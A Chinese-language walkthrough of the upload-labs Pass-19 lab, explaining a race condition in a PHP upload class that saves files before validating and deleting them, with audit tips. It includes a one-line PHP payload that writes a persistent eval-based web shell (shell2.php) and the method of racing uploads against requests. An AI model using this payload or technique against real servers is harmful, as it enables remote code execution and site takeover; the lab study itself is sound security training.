# upload-labs Pass-19 条件竞争（上传类）

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-19 |
| 逻辑 | 用 `MyUpload` 类上传，**先落地再判断** |
| 绕过 | 条件竞争 |

## 一、源码

```php
require_once("./myupload.php");
$imgFileName = time();
$u = new MyUpload($_FILES['upload_file']['name'], $_FILES['upload_file']['tmp_name'],
                  $_FILES['upload_file']['size'], $imgFileName);
$status_code = $u->upload(UPLOAD_PATH);

switch ($status_code) {
    case 1:  $is_upload = true; break;
    case 2:  $msg = '文件已经存在，或者没有改变文件名'; break;
    case -1: $msg = '找不到临时文件'; break;
    case -2: $msg = '上传目录不可写'; break;
    case -3: $msg = '无法上传到目标文件夹'; break;
    case -4: $msg = '上传的文件过大'; break;
    case -5: $msg = '同名文件已存在'; break;
    case -6: $msg = '文件无法复制到目标目录'; break;
}
```

**真正的逻辑在 `myupload.php` 里。**

## 二、要点

**`MyUpload` 类的 `upload()` 方法通常会：**

1. 校验（扩展名/大小）
2. `move_uploaded_file`
3. 如果校验失败 → 删除

**又是一个"先写后删"的结构 → 条件竞争。**

## 三、绕过

**和 Pass-18 一样的套路：**

```
一边高频上传 shell.php
一边高频访问 http://靶场/upload/shell.php
```

**payload 用"写文件"型：**

```php
<?php fputs(fopen('shell2.php','w'),'<?php @eval($_POST[cmd]);?>'); ?>
```

**抢到一次执行，就留下 `shell2.php`。**

## 四、审计建议

**打开 `Pass-19/myupload.php`，重点看 `upload()` 方法：**

| 看什么 | 为什么 |
| --- | --- |
| 先 `move_uploaded_file` 还是先校验 | 决定能不能竞争 |
| 失败后是 `unlink` 还是 `return` | 会不会留下文件 |
| 文件名怎么生成 | 会不会被覆盖 |

## 五、一句话

> **类封装不改变逻辑——只要"先落地后检查"，就有竞争窗口。**
